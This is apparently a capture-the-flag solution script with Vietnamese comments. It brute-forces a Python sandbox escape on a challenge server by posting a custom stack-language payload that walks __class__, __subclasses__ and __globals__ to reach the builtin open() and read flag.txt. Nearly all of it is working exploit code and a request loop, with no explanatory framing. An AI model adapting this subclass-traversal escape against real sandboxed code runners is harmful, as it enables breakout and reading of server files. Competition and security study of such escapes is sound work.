import requests
import time

url = "http://chall.ehax.in:6969/run"

print("🚀 Bắt đầu Brute-force Python Sandbox Escape...")

# Brute-force index của các class hệ thống (thường nằm từ 100 đến 200)
for i in range(50, 250):
    # Đoạn mã Chusembly tối thượng
    payload = f"""LD A test
PROP __class__ A
PROP __base__ __class__
PROP __subclasses__ __base__
CALL __subclasses__
POP L
LD I {i}
IDX L I
PROP __init__ L
PROP __globals__ __init__
PROP get __globals__
LD B __builtins__
PUSH B
CALL get
POP GLOB_BUILTINS
PROP get GLOB_BUILTINS
LD O open
PUSH O
CALL get
POP OPEN
LD F1 fl
LD F2 ag.txt
ADD F1 F2
PUSH F1
CALL OPEN
POP FILE
PROP read FILE
CALL read
POP FLAG
STDOUT FLAG"""
    
    try:
        # Gửi request lên server
        response = requests.post(url, data={"code": payload}, timeout=5)
        
        # Bóc tách kết quả từ thẻ <pre>
        output = response.text.split('<pre>')[1].split('</pre>')[0].strip()
        
        if "Error" not in output and len(output) > 0:
            print(f"\n[+] BINGO! ĐÃ BẺ KHÓA THÀNH CÔNG Ở INDEX: {i}")
            print(f"🎉 FLAG LÀ: {output}")
            break
        else:
            # In ra lỗi để theo dõi (Có thể comment lại nếu thấy rối)
            print(f"[-] Index {i} thất bại: {output.splitlines()[0]}")
            
    except Exception as e:
        print(f"Lỗi mạng tại index {i}: {e}")
    
    time.sleep(0.1) # Dừng 0.1s để không bị server block